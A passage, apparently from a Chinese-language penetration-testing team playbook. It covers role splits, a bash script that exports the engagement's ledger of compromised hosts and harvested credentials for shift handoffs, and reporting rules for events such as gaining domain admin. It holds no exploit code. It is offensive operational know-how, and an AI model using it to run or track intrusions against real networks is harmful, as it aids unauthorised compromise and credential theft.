| 模式 | 编成 | 适用 | 瓶颈 |
|---|---|---|---|
| 单人全栈 | 1 人 | 目标 ≤15 台、≤3 天 | 无沟通开销，卡个人节奏 |
| 分阶段三人组 | 侦察/打点/后渗透 | 目标 >80 台或跨多网段 | 必须台账做唯一事实源，否则重复打 |

```text
侦察手  : 只写 assets 的 ip/hostname/os/ports/reach/net_seg；不碰 creds、不执行 exploit
打点手  : 只消费 stage='recon' 且 score>=50；产出 creds + stage='foothold'
后渗透手: 只消费 stage in ('foothold','privesc')；产出 stage='lateral'/'objective' + findings
规则    : 谁改 stage 谁写 actions 行；同一 asset 同时只有一个 owner
```
## 25. 交接规范

换人只交四样，缺一样算未交接：

```bash
OUT="$ROOT/reports/handoff_$(date -u +%Y%m%dT%H%M).md"
{ echo "# 交接 @ $(date -u +%FT%TZ) from=$1 to=$2"
  echo "## 1 台账快照"; sqlite3 -header -csv "$DB" "select asset_id,ip,hostname,role,stage,score,priv_level,owner from assets order by score desc;"
  echo "## 2 有效凭据"; sqlite3 -header -csv "$DB" "select domain,username,kind,secret,valid_on,admin_on,source from creds where valid_on>0;"
  echo "## 3 未完成项"; sqlite3 -header -csv "$DB" "select asset_id,ip,stage,notes from assets where stage in ('foothold','privesc','lateral');"
  echo "## 4 坑";       sqlite3 -header -csv "$DB" "select ip,risk_flag,notes from assets where risk_flag<>'clean';"
  echo "## 5 下一步";   sqlite3 -header -csv "$DB" "select ip,hostname,score,stage from assets where stage not in ('dead','objective') order by score desc limit 5;"
} > "$OUT"; echo "交接包: $OUT"
```
口头必须确认三句：现在打到哪、凭据在哪、下一秒干什么。
## 26. 沟通纪律

| 类别 | 内容 | 时效 | 通道 |
|---|---|---|---|
| 实时必报 | 拿到域管/root；进入新网段；触发告警或拦截；目标下线/蓝屏；发现交付级数据 | ≤5 分钟 | 语音/群直呼 |
| 当日必报 | 阶段切换；预算超 20%；新凭据源（配置/仓库/GPO） | 收工前 | 状态模板 |
| 只进文件 | 明文口令、hash、ticket、导出数据 | 不入聊天 | `creds` 表 + `loot/`（600） |

```bash
chmod 600 "$ROOT/creds"/* "$ROOT/state/eng.db" 2>/dev/null; sqlite3 "$DB" "select 'cred#'||id||' user='||username from creds where id=42;"   # 聊天只发引用
# 日报强制三行：打穿 14/47（objective 3）| 新凭据 2（域用户）| 卡点 10.20.3.14 提权 | 下一步 换 printspooler
```
